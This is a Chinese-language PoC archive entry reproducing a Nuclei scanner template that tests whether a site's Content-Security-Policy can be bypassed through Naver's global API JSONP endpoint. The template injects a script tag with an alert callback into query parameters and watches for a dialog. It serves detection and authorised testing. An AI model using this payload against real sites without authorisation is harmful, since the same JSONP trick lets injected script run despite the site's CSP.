---
title: 'naver-global-apis-csp-bypass: Content-Security-Policy Bypass - Naver Global APIs'
cve: ''
severity: 中危
type: ''
vendor: ''
product: naver-global-apis
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/naver-global-apis-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/wGRi6L9hREQ2nwr5fJPGEGjBxd1Sm6YjV6VWlrtEaaLh-RqWdc-W-qlHSjB36eXaG82RMeQnIeArsv4ng_hpGVXzXHFvDOzrdFFBaeySPZeA_j1O5CQquzUVkp8ix9Qo
references:
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://blog.voorivex.team/a-weird-csp-bypass-led-to-35k-bounty
- https://portswigger.net/web-security/cross-site-scripting/content-security-policy/lab-csp-bypass
- https://cve.naver.com/detail/cve-2025-62585.html
- https://payatu.com/blog/content-security-policy/
- https://www.clear-gate.com/blog/bypassing-content-security-policy-csp/
---

# naver-global-apis-csp-bypass: Content-Security-Policy Bypass - Naver Global APIs

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wGRi6L9hREQ2nwr5fJPGEGjBxd1Sm6YjV6VWlrtEaaLh-RqWdc-W-qlHSjB36eXaG82RMeQnIeArsv4ng_hpGVXzXHFvDOzrdFFBaeySPZeA_j1O5CQquzUVkp8ix9Qo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：naver-global-apis
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: naver-global-apis-csp-bypass

info:
  name: Content-Security-Policy Bypass - Naver Global APIs
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,naver-global-apis,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "naver.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: naver_global_apis_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://global.apis.naver.com/commentBox/cbox/web_neo_list_jsonp.json?_callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "naver_global_apis_csp_xss == true"
# digest: 4a0a004730450221009b94102f0be41a6bcec3b10f3e8132aa5b358ae6616064455504f813f7f2a0c20220730881ad3a1cd6af3875835f75dbaa6c25186be112010bfff3dd8e87cb4a92f1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_naver-global-apis-csp-bypass-content-security-policy-bypass-naver-global-apis.yaml`](../../pocs/2025/2025_naver-global-apis-csp-bypass-content-security-policy-bypass-naver-global-apis.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/naver-global-apis-csp-bypass.yaml
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://blog.voorivex.team/a-weird-csp-bypass-led-to-35k-bounty
- https://portswigger.net/web-security/cross-site-scripting/content-security-policy/lab-csp-bypass
- https://cve.naver.com/detail/cve-2025-62585.html
- https://payatu.com/blog/content-security-policy/
- https://www.clear-gate.com/blog/bypassing-content-security-policy-csp/
